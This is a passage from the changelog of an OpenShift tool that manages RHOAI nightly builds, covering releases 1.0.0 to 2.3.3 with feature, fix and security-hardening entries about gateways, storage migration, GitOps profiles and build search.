- Publish refuses a model whose spec was changed since this tool set it
  up (image, model URI, preset, command, environment; an editor could do
  that before a cluster-admin publishes it);
  MaaS setup and publish refuse a `models-as-a-service` or infrastructure
  namespace a user made with a project request (MaaS adopts it); the MLflow
  and dashboard addresses in copied commands are single-quoted and must be
  plain https addresses. SECURITY.md corrects what a leaked ServiceAccount
  token can do with Secrets (mint any ServiceAccount's token), why the
  model token Role passes the escalation check, and the `list gateways`
  check, and documents the SeaweedFS admin Route's unauthenticated
  `/metrics`.
- **Inference gateway: only the projects on its list.** The gateway this
  tool creates accepted routes from every namespace (`from: All`, the RHOAI
  chart's default until August 2026), so a route in any project with a
  model's exact path took over that model's calls and its callers' tokens
  (confirmed live). Both listeners now list the projects they allow by
  name, as RHOAI documents the gateway (`allowedRoutes` `from: Selector`,
  `kubernetes.io/metadata.name In [...]`): the gateway's own namespace and
  each project a model is set up in, added before the model is created. A
  model deployed elsewhere (in the dashboard, say) in a project not on the
  list never becomes ready; the Models tab and the Overview name it, with
  **Allow <project>**. A gateway an earlier build made gets the list at its
  next change, with the projects of this tool's own models on it; other
  projects with models there are named with **Allow <project>** (anyone
  who can edit an allowed project can attach routes to the gateway, so a
  dummy LLMInferenceService no longer gets its project listed). Someone
  else's
  gateway is not changed: the tab says which projects it allows and gives
  RHOAI's step for a cluster admin.
- The MLflow samples and the playground no longer follow HTTP redirects
  with the app's token: a 3xx answer is reported as an error that says
  where it pointed.
- MaaS tab, Authorino TLS commands: the certificate Secret's name read from
  Authorino's CR must be a valid Kubernetes name, or no commands are shown
  and the tab says why; every substitution is shell-quoted.
- **S3 storage migration: the tool's own namespace only, and new keys.**
  Namespace `minio` counts as an earlier version's storage only when the
  namespace shows the tool made it (its label, or the earliest versions'
  POST without a project requester), so `oc new-project minio` with planted
  objects is ignored and shown as not this tool's. Migrate storage gives the
  new storage new keys and gives them to the pipeline servers it moves; the
  old keys are used only by the copy Job, through a Secret the Job owns
  (`seaweedfs-migrate-source`, one new RBAC rule).
- Copy-paste commands: addresses from the cluster (a model's address, a
  pipeline server's API, the MaaS address) are single-quoted, and the server
  shows only plain https addresses, saying why when it hides one.

## [2.3.3] - 2026-11-16

### Fixed

- Local development (`dev.sh`): the webpack dev server gzipped the proxied
  API responses, which buffered the streamed progress of an operation until
  it ended, so the page showed "Update: starting" for the whole update.
  Compression is now off for the dev server; the deployed app has no such
  proxy and was not affected.

- OpenShift 5 clusters: the oauth-proxy image is now pulled from the
  `openshift5` registry namespace instead of `openshift4`, matching the
  cluster's major version. On OpenShift 5 the `openshift4` path has no
  matching tag, so the proxy pod stayed in `ImagePullBackOff` and the app
  never started. Detection still honours an explicit `OAUTH_PROXY_IMAGE`,
  and 4.x clusters are unchanged.

### Security

- Go 1.27.4 (CI, the image build and the GitHub workflows): fixes the
  net/http advisory GO-2026-6859 that govulncheck reports with 1.27.3.

## [2.3.2] - 2026-11-06

2.3.1 was tagged with the same fix but never published: a clock-dependent
test failed its pipelines. Its GitLab tag remains; there is no 2.3.1 image
or installer.

### Fixed

- A Build Explorer test expected "Committed 3w ago" of a fixed date and
  started failing a month later; it now accepts any age.

- The 3.7 builds were missing from the Status page, the Build Explorer and
  the update check: the tag scan read at most 30 pages of the registry's
  tag list from each of a few fixed start points, and 3,600 per-commit tags
  (`rhoai-3.6-<sha>`, `rhoai-3.6-ea.N-<sha>`) had come to lie between
  `rhoai-3.5` and `rhoai-3.7-ea.1`, with no start point between them. The
  list is in a locale order that ignores punctuation, so no cursor can skip
  a version's block reliably either. The release tags are now found by
  asking the registry whether each name exists (`HEAD manifests/<tag>`):
  the minors of each major in batches (a minor counts when its GA tag or
  its first EA exists), then each minor's EAs and patches, stopping after a
  run of misses. A few hundred small requests per scan, cached for five
  minutes as before, and a version is never skipped however many commit
  tags surround it. A probe that found a tag also caches its digest.

## [2.3.0] - 2026-10-30

### Added

- Dashboard Dev shows the commit of every PR or main build and its distance
  from upstream `main`: `GET /api/dashboard/builds` reads each running
  image's labels (anonymously; `quay.io/opendatahub` is public) for its
  commit, build date and repository, asks GitHub how the commit relates to
  the branch it tracks (`opendatahub-io/odh-dashboard` `main` for a main
  build, the PR's head commit for a PR build) and resolves the tag the build
  was deployed from. The containers card shows the short commit as a link,
  "built"/"committed" times, and a chip: *Up to date with main*, *N commits
  behind main* with a Compare link, *Not on main*, *Latest commit of PR #N*,
  *PR #N has M newer commits*, *PR #N merged*, or *Distance from main
  unknown* with the reason. When the tag has moved on, the card lists the
  newer build and a notice above it says to deploy again; the existing
  Deploy actions pick it up. The route is separate from the polled state
  because registry and GitHub reads take seconds; GitHub answers are cached
  (compare of two SHAs for good, `main`'s head for 5 minutes, a tag's digest
  for a minute) and a rate limit leaves the distance unknown with the retry
  time instead of failing. Anonymous GitHub allows 60 requests per hour per
  egress IP; `GITHUB_TOKEN` on the Deployment raises it to 5000. Off in the
  gitops profile like the rest of Dashboard Dev.
- The Build Explorer search takes the URL of a GitHub PR (or `owner/name#N`)
  of any RHOAI component repository, not only `#N` of
  opendatahub-io/odh-dashboard: `GET /api/build-explorer/contains` takes a
  `repo` of `opendatahub-io`, `red-hat-data-services`, `kubeflow`, `kserve`,
  `trustyai-explainability`, `llm-d`, `feast-dev` or `ray-project` (the
  upstreams the RHOAI forks come from; anything else is a 400, since the
  server asks GitHub with its own token) and finds the build's component
  image by its `git.url` label, the `red-hat-data-services` fork of that name
  (or the repository itself), instead of a fixed image name. A fork that
  cherry-picks or rebases upstream changes has different commit SHAs, so a
  PR it took that way shows as *Does not contain* (forks of one GitHub
  network resolve each other's SHAs, so the compare answers); *Unknown
  (commit not on GitHub)* only appears for a SHA GitHub does not know at all.
- A commit SHA, or the URL of a GitHub commit, is searched by containment,
  like a PR: the same route takes `commit=` (7 to 40 hex), resolves it on the
  repository and then on the fork (upstream odh-dashboard SHAs exist in the
  fork, which merges `upstream/main`) and compares each build's component
  commit with it. Only when GitHub knows the commit nowhere does the page
  fall back to the old scan for a component image built from exactly that
  commit, and says so. The response describes a commit with `commit`,
  `commitDate`, `commitTitle` and `commitURL`.
- The search results start with one sentence: *PR #5123 is in the installed
  build and rhoai-3.6.*, *No build contains PR #5123 yet: it was merged 2h
  ago, after the newest build (9h ago).*, *No checked build contains PR
  #5123.* or, when no build could be checked, *Could not tell whether any
  build contains PR #5123.*, with a subtle line for the rest (*Not in
  rhoai-3.5 and rhoai-3.4. 4 older builds were built before the merge. 3
  builds could not be checked (GitHub rate limit).*). A commit's title is on
  the header line (*Commit 6c8ac6e: Show the model deployment status.
  Committed 1d ago in opendatahub-io/odh-dashboard.*).
- `/builds?q=<text>` runs that search once the builds are listed, again when
  the URL changes while the page is open, and submitting a search writes it
  to the URL, so a search can be shared. The Status page's `?image=` link
  keeps working.
- Dashboard Dev's containers card links each PR or main build's commit to
  the Build Explorer search for it (*Find in nightlies*), as the commit's
  GitHub URL, so the search knows the repository.

- When no nightly contains a PR or commit, the Build Explorer explains why
  in plain words under *Why no nightly has it yet*: for odh-dashboard, the
  road a change travels (`main` → the `stable` branch, updated in batches →
  Red Hat's copy, red-hat-data-services/odh-dashboard → the release branch →
  the nightly) and whether `stable` has the change yet, with its last update
  time (one branch read and one compare, cached); for other components, that
  nightlies come from Red Hat's copy of the repository, which takes upstream
  changes on its own schedule. The "how contains is decided" popover and the
  README say the same without assuming the reader knows the repositories.

### Changed

- A nightly pushed more than an hour before the PR was merged (or before the
  searched commit) cannot contain it, so the search answers it from the
  build's date label alone: *Does not contain, built before the merge*, with
  no catalog or GitHub read. The hour allows for clock differences between a
  committer's machine and the registry. The page does the same for the
  builds whose date it already has, without a request. A PR search over 25
  builds now reads only the builds newer than the merge.
- The image label cache holds 10000 entries instead of 2000 (25 builds x
  165 images), so a search over every build stays warm.
- Wording: the commit search's finished line no longer says that later builds
  also contain the commit; a build whose component image has no commit label
  names that image; the help popover and the placeholder (*Image, commit SHA,
  PR # or PR URL*) list what can be searched. The results table's third
  column is *Commit in build* (the component is named in the header popover),
  the search field is wide enough for its placeholder on desktop, and the
  installed build is "the installed build" in sentences.

- Deploy latest main writes the build under its commit tag,
  `quay.io/opendatahub/<repo>:<commit tag>@sha256:...`, so the page and
  `oc get deploy` name the commit instead of a tag that moves dozens of
  times a day. Both pipelines publish such a tag next to the floating one:
  Konflux tags every push build with the full 40-hex commit (next to
  `odh-stable`, the RHOAI build) and OpenShift CI's postsubmit mirrors `main`
  to `main-<first 7 hex of the commit>` (the ODH build); the same scheme holds
  for every module repository. Deploy reads the resolved digest's commit
  label and checks that the commit tag exists for the same digest; without a
  commit label, without the tag, or when it has moved, the floating tag is
  kept as before. The session still records the floating tag, so the page
  keeps saying "Latest main". PR builds keep their `odh-pr-<N>`/`pr-<N>` tag.
- The image label reader falls back from `git.url` to `vcs-url` and
  `io.openshift.build.source-location` (the OpenShift CI images have no
  `git.url`); `org.opencontainers.image.revision` is never read, since on
  those images it is not the source commit.

### Fixed

- The Components page showed a dash instead of a commit for the MLflow
  server: its Deployment names `quay.io/opendatahub/mlflow:odh-stable`, a
  floating tag of an ODH repository, and labels were read only for `rhoai/`
  images pinned by digest. Labels are now read for ODH images too, from the
  digest a running pod reports when the Deployment names a tag. An image
  whose registry read failed or timed out was never asked about again until
  Refresh or a reload; the page now asks again, in the background, five
  minutes later. The dash of an image that is not an RHOAI or ODH build (the
  dashboard redirect's UBI nginx) says so in its tooltip instead of "Not
  recorded in the image labels".
- An ODH (OpenShift CI) build showed the wrong build date and version:
  "built 20h ago · committed 4h ago" on Dashboard Dev, and `9.8` as a
  version on Components, because those images carry the UBI base image's
  `build-date` and `version` labels. For an image with an
  `io.openshift.build.commit.id` label the build date is now the image
  config's `created` time and no version is shown.
- A Dashboard Dev PR build (RHOAI flavour) showed *Distance from PR
  unknown: opendatahub-io/odh-dashboard has no pull request*, because the
  image's `git.url` label names the branch's repository, the contributor's
  fork, and the PR was looked up there. PR builds are now compared in
  upstream `opendatahub-io/odh-dashboard`, where the PR and its commits
  live. An ODH (OpenShift CI) PR build has no commit label at all (the
  `vcs-ref` is empty on PR builds, not on main builds); the card says so
  instead of "The image has no commit label."
- The Components row of a Deployment with several containers described the
  first one: `rhods-dashboard` showed the kube-rbac-proxy sidecar's image
  and commit. The row now describes the container named like the
  Deployment, else the first container that is not a known sidecar.
- The Status page could show an old "latest nightly" on the first load after
  hours without a poll (a closed tab, an expired session) until the next poll
  or a click on Refresh: the latest-build comparison was served from the cache
  whatever its age while a refresh ran in the background. A comparison older
  than five minutes is now looked up before answering, with the same timeout
  and error handling as a first poll; entries between one and five minutes
  old are still served while they refresh.
- docs/GITOPS.md said Renovate's `helm-values` manager does not read the
  chart's image values and sketched a regex manager for them, which would
  track each image twice: the manager reads any string under a key ending in
  `image` (`parameters.IMAGE`, `parameters.OAUTH_PROXY_IMAGE`,
  `gitops.cliImage`). Section 3 now shows ai-grid-tenant's setup: the
  `helm-values` manager for the images (with a pattern for
  `values-<cluster>.yaml`), a regex manager only for the chart's
  `targetRevision` by GitHub releases, one group for the chart and its
  image, and digest-only updates for the oauth-proxy and CLI images.

## [2.2.0] - 2026-10-27

### Added

- A Helm chart, `deploy/chart`, so Argo CD can deploy the updater from a
  GitOps repository at a release tag ([docs/GITOPS.md](docs/GITOPS.md)). It
  renders `deploy/template.yaml` itself (a copy in the chart, checked by
  `make check-chart`, CI and the release guard), so the template stays the
  only definition of the app's objects. Hooks replace `install.sh`'s
  imperative steps: a Sync hook Job creates the cookie Secret once and never
  replaces it, a PostSync hook Job adds the ConsoleLink. Every image is
  pinned by digest in Git (the updater, oauth-proxy and the hook image); an
  image without a digest, an unknown or misspelled value, or an image tag
  that names another release than the chart's fails the render. That last
  check compares the tag only: docs/GITOPS.md says how to check the digest's
  commit.
- Template parameter `INSTALL_METHOD` (empty by default; the chart sets
  `gitops`), passed to the app: on a GitOps install the "vX.Y.Z is
  available" and "deployment is out of date" notices and the help dialog say
  to change the chart's `targetRevision` and image in Git instead of running
  `install.sh`. `GET /api/version` reports it as `installMethod`. Older
  templates lack it and keep the `install.sh` wording, so
  `TEMPLATE_REVISION` stays 4.
- `make chart`, `make check-chart` and `make test-chart`
  (`scripts/test-chart.sh`), and a `chart` job in GitLab CI and GitHub
  Actions with Helm v3.22.1, checked by SHA-256.
- The release guard also checks that `deploy/chart/Chart.yaml` names the
  release (`version` X.Y.Z, `appVersion` vX.Y.Z), and the release notes name
  the chart.
- Profiles ([docs/GITOPS.md, section 11](docs/GITOPS.md#11-profiles)):
  setting `PROFILE` (Template parameter, empty = `full`) picks what the
  updater may do; any other value than `full` or `gitops` stops it at
  startup, and `GET /api/version` reports it as `profile`. `full` is every
  feature, unchanged. `gitops`, for clusters where Argo CD manages RHOAI,
  allows only Update (its Argo CD path: install the build the Git-managed
  catalog serves; refused unless Argo CD manages CatalogSource
  `rhoai-catalog-dev`), its dry run, and the Status, Components and
  Diagnostics reads, which then need cluster-admin like every change. Every
  other route answers 403 `profile_gitops` before any API call; the UI hides
  those pages and actions and says why. In that profile Update never creates
  the operator namespace or OperatorGroup and never ends a Dashboard Dev
  session; it refuses instead.
- The chart's `profile` value, `gitops` by default: it renders the
  Template's objects without its RBAC plus `deploy/rbac-gitops.yaml`, the
  RBAC the gitops profile reaches and nothing more (cluster-wide reads only;
  no Secret, Deployment, namespace, webhook, CatalogSource or OperatorGroup
  writes), and a ValidatingAdmissionPolicy that lets the updater's
  ServiceAccount write only Subscription `rhods-operator` from
  `rhoai-catalog-dev` with at most the environment variables of
  `gitops.subscriptionEnvAllowlist` (default `DISABLE_DSC_CONFIG`) in
  `spec.config`, approve or delete only rhods-operator InstallPlans, delete
  only rhods-operator CSVs, and no CatalogSource or OperatorGroup. In that
  profile Update reads the build from the catalog Git manages instead of a
  temporary verification catalog, checks before deleting anything that the
  policy allows the Subscription it creates and the one it would restore,
  and runs only while the policy and its binding are exactly this
  release's, rendered with the pod's settings (checked at startup, every
  minute, before each Update and before its first deletion; 503
  `admission_policy_missing` otherwise). The gitops profile needs OpenShift
  4.17 or later. `profile: full` renders as before. Tests derive the RBAC
  from a call graph of the gitops routes, prove no catalog write is
  reachable, and evaluate the policy's CEL with cel-go (a new test-only
  dependency, `github.com/google/cel-go`) on shared cases next to the Go
  rule. `TEMPLATE_REVISION` stays 4: the full profile's template RBAC is
  unchanged, the new Template parameter `SUBSCRIPTION_ENV_ALLOWLIST` and
  variable `GITOPS_ADMISSION_POLICY` are read only in the gitops profile,
  and an install without `PROFILE` runs the full profile.
- A nightly catalog that an ACM policy enforces counts as managed, as one
  Argo CD tracks does: `config-policy-controller` owns its `f:spec` in
  `managedFields` (read from the same GET; no new RBAC). Both profiles leave
  it as the policy sets it and install the build it serves; the gitops
  profile runs on it; messages and the Status page name the policy.
  `GET /api/status` reports `catalogSource.managedByACM`.

### Changed

- The chart deploys only on clusters that run RHOAI: with `profile: gitops`
  its RBAC has a Role in RHOAI's operator namespace, so a sync fails where
  that namespace does not exist. docs/GITOPS.md (sections 5 and 9) and the
  chart's values say so, and how an ApplicationSet selects only such
  clusters.
- The gitops profile never contacts Quay, another registry or GitHub, and
  reads no Secret: every page's build information comes from the cluster
  ([docs/GITOPS.md](docs/GITOPS.md#no-registry-access)). The dry run's
  version check uses the head the catalog serves (PackageManifest); the
  Status page's *Latest* row says a newer nightly arrives as a change in
  Git (no Quay lookup, no 401); Components shows the operator build from
  the installed CSV and no image labels, and takes DSC defaults from the
  CSV's `alm-examples` only; Diagnostics has no pull-secret check; the
  updater's own release check is off (`pinnedInGit`; the chart pins it in
  Git). Update and its dry run no longer read
  `kube-system/additional-pull-secret`: they say the cluster's own pull
  secrets are used, and the Status page shows the secret as *Not used*.
  `deploy/rbac-gitops.yaml` renders its Role in `kube-system` with no rules,
  under the name `install.sh` used, so moving an install to Argo CD removes
  `install.sh`'s Secret grant; Diagnostics reports (with
  SelfSubjectAccessReviews) when the ServiceAccount can still read Secrets. A test on the
  profile's reference graph fails when anything it reaches sends a request
  to another host than the API server. The full profile is unchanged.

### Fixed

- Recovery after a failed Update, Reinstall or Re-deploy deleted whatever
  operator Subscription it found. It now deletes only the one the operation
  applied (its UID, from the apply's answer), and leaves a replacement, and
  the CSVs installed for it, alone and reports it.
- Update's managed path (Argo CD or an ACM policy sets the catalog, both
  profiles) read the head to check from the catalog's PackageManifest,
  which can still describe the previous catalog right after Git changes the
  image. After a rollback in Git, the downgrade check could pass and OLM
  install the older build. The recreated Subscription now pins
  `startingCSV` to the checked head, and the restore pins the removed CSV,
  so OLM installs exactly those or nothing (`resolution_failed`).
- Update under Argo CD: when someone replaced the operator Subscription
  just before Update deleted it, Update left the replacement alone, but its
  automatic restore then deleted the replacement and re-applied the old
  Subscription. The restore now leaves it alone too and reports it.

## [2.1.0] - 2026-10-14

### Added

- Clusters where Argo CD (OpenShift GitOps) manages RHOAI. The tool notices
  Argo CD's tracking annotation on the nightly CatalogSource, the operator
  Subscription and the DataScienceCluster, and works with Git as the source
  of truth (RUNBOOK §13; no change to the Argo CD Application is needed):
  - Git picks the build: the catalog image stays as Git sets it. The Status
    page shows the build Git set, whether the operator runs it (**Install
    pending** when Git moved to a build of the same version, which OLM does
    not install by itself), and a newer nightly in Quay as the image to put
    in Git.
  - Update becomes *Install the build the catalog serves*: it keeps the
    channel Git sets, deletes the old CSV, and deletes the Subscription only
    right before recreating it with Argo CD's tracking and labels, so Argo
    CD does not recreate it from Git in between (a self-heal sync that
    follows finds it unchanged). Any other image is refused before anything
    changes.
  - Re-deploy, Reinstall and *Create the DataScienceCluster* are off while
    Argo CD manages the operator, and DSC repairs and Diagnostics' *disable
    component* while it manages the DSC: Argo CD would undo them.
    Diagnostics' prerequisite-operator guidance says to add the operator in
    Git instead.
  - Update checks, after OLM reports success, that the installed CSV is the
    build it verified (`containerImage` and `createdAt` annotations), and
    reports `install_mismatch` otherwise instead of success.
- `GET /api/status` reports `subscription.managedBy`,
  `catalogSource.managedBy`, `dscManagedBy` and, under Argo CD,
  `catalogServes` (the catalog's head CSV, its build, and whether it is
  installed).

### Security

- Go 1.27.2 (CI, the image build and the GitHub workflows): fixes the
  net/http, HTTP/2, crypto/tls and net/textproto advisories GO-2026-6603,
  6605, 6607 to 6613 and 6617 that govulncheck reports with 1.27.1.

## [2.0.1] - 2026-10-07

### Upgrade notes

- Upgrading from v2.0.0 or any earlier build: download and run the
  `install.sh` of v2.0.1 (commands at the end of these notes; pass the
  options your install was made with, such as `--namespace`, `--app-name`
  and `--image-repo`). From a clone: `git checkout v2.0.1 && make upgrade`.
- Reload open app pages after upgrading: a DSC repair from a page loaded
  before v2.0.1 is refused with a "refresh and review" message.
- Same template as v2.0.0 (revision 4): no RBAC change, no full redeploy.

### Fixed

- RHOAI 3.6 nightlies serve DataScienceCluster v3: the Components page no
  longer fails with "GitHub returned HTTP 404" for
  `datasciencecluster_v1_datasciencecluster.yaml`. The DataScienceCluster,
  DSCInitialization, Platform and Dashboard CR API versions come from API
  discovery (preferred first, then newest first) instead of a fixed v2/v1
  list; DSC defaults accept an alm-examples example of any version, and the
  GitHub fallback tries the sample of each served version.
- A DSC is only compared with (and reset to, or created from) defaults of
  the version it is read at. When the operator's conversion webhook cannot
  convert it to the preferred version, it is read at the next version that
  works, the Components page says so, and a missing defaults version is
  explained instead of showing a sample URL.
- The Components page's "Edit in console" link uses the DSC's version
  instead of v2.
- DataScienceCluster v3 nests parts under a component (`dashboard.standard`,
  `kserve.nim`, `data.featureStore`). "Reset to version defaults" now lists
  each part it would switch to Removed, including the enabled parts of a
  component switched off, and both repairs refuse while the part's module
  could hang in deletion, as for whole components.
- A DSC repair runs only at the API version its preview was computed at; if
  the DSC is read at another version by then (for example after an operator
  update fixed the conversion), it asks to refresh and changes nothing.
  The reset dialog enables Confirm only when its defaults preview matches
  the version and operator the page compared with (otherwise it says the
  DataScienceCluster changed and offers Refresh), and a reset runs only if
  it would switch to Removed exactly the components the dialog listed.
- A part the installed CRD does not define (for example an old
  `dashboard.legacyPart`) is pruned by "Remove invalid fields" without the
  deletion checks of the component's module.

### Added

- Diagnostics "API versions": reports a RHOAI CRD version that the
  operator's conversion webhook cannot convert to (one problem per kind,
  with the API server's message, the versions that work, and read-only
  commands), as when a nightly's operator image is older than the CRDs of
  its bundle. Each served version is checked on its first object; with no
  object it could read, the check warns instead of passing. See
  [RUNBOOK §11.8](RUNBOOK.md#118-the-operator-cannot-convert-a-crd-version).
- The "vX.Y.Z is available" notice shows that release's installer as a
  command to copy (only for a plain https download URL, quoted), with the
  git route as the alternative. For this project
  it downloads from the public GitHub mirror, because the GitLab project's
  release assets need a sign-in; the GitLab release notes do the same. See [docs/UPGRADING.md](docs/UPGRADING.md#patch-and-minor-releases).

## [2.0.0] - 2026-10-06

### Upgrade notes

- **Requires a full redeploy** (template revision 4; v1.0.0 has revision 2).
  Use the `install.sh` of v2.0.0, or `git checkout v2.0.0 && make upgrade`.
  Deployments that still pull `:latest` stay on v1.x: `:latest` no longer
  moves to a new major version by itself. See [docs/UPGRADING.md](docs/UPGRADING.md).
- **RBAC changes:** the ClusterRole adds `get` on `operator.openshift.io`
  objects named `cluster` (prerequisite operands), `list` on cert-manager
  `Certificates`, and the SeaweedFS objects (`seaweedfs` Deployment and
  Service, `seaweedfs-pvc`, `seaweedfs-ingress`); it keeps `delete` on the
  MinIO objects only to remove them.
- **S3 test storage moves from MinIO to SeaweedFS** on the next storage setup
  or repair. SeaweedFS starts empty; the old `minio-pvc` is kept until
  teardown. Rollback steps: [RUNBOOK §10.1](RUNBOOK.md#101-migrate-storage-from-an-earlier-version).
- New template parameters `IMAGE_REPOSITORY` and `RELEASES_URL` (the update
  check); `install.sh` and `make` pass the repository they install from.

### Added

- Versioned releases: `vX.Y.Z` tags build an immutable `:vX.Y.Z` image, move
  `:vMAJOR`, and move `:latest` only within its major version (a manual CI job
  promotes it across majors). Pushes to `main` publish `:main` and the commit
  tag, never `:latest`. GitLab and GitHub Releases carry the notes,
  `install.sh` and `deploy/template.yaml`.
- `install.sh`, attached to every release: installs or upgrades exactly that
  release with only `oc` and `curl`, no clone. `make deploy`, `upgrade`,
  `rollback` and `resolve-image` run the same script.
- `make release VERSION=vX.Y.Z`, with the release guard (CHANGELOG entry, and
  a higher MAJOR whenever the template revision changes).
- The masthead shows the running release; a dismissible notice says when a
  newer release exists, and when it needs a full redeploy.
- Diagnostics explain why the DataScienceCluster is not ready (the DSC
  readiness doctor): classified causes per component, linked to the problems
  that fix them; a missing operand CR of a prerequisite operator; stale
  module roll-ups only across scans; Certificates that cert-manager has not
  issued, including a Ready Certificate whose Secret is gone.
- The Components page shows a not-ready component's classified cause.

### Changed

- The S3 test storage is SeaweedFS instead of MinIO, with recovery from
  interrupted setups; its status comes from the serving configuration, and
  an incomplete storage shows its reason as a warning.
- `TAG` defaults to the release tag HEAD is on; without one, `make deploy` and
  `make upgrade` ask for a release checkout or an explicit `TAG=main` /
  `TAG=<commit>`.
- The restart fix resolves `maxSurge` and `maxUnavailable` like the
  Deployment controller.

### Documentation

- A visual guide: README tour, a step-by-step QUICKSTART, UPGRADING (with the
  pre-v1 deployment variants verified live) and RUNBOOK troubleshooting, with
  annotated crops, light and dark screenshots, GIFs and Mermaid diagrams. All
  images come from a mock backend (`make docs-screenshots`), never a real cluster.

### Fixed

- Small UI text and layout issues found while capturing the docs: a missing
  full stop in the remote-operation banner, a sentence starting in lower case
  in the module back-off problem, a repeated tag in the Build Explorer compare
  header, the S3 storage row squeezing its text on mid-size windows, the S3
  storage title naming SeaweedFS while MinIO still runs, and "Not managed by
  this tool" shown for resources that do not exist.

### Security

- Test credentials are built at run time instead of being committed, so leak
  scanners do not flag them.
- SECURITY.md notes that SeaweedFS logs the S3 access key ID at startup.

## [1.0.0] - 2026-10-06

First release (template revision 2): the image is deployed by digest and
checked against the template of its own commit, the oauth-proxy cookie secret
lives in a Secret, RBAC is least-privilege with namespace-suffixed names,
cluster operations hold a cross-pod lock, and the UI covers Status,
Components, Build Explorer, Dashboard Dev, Test resources and Diagnostics.
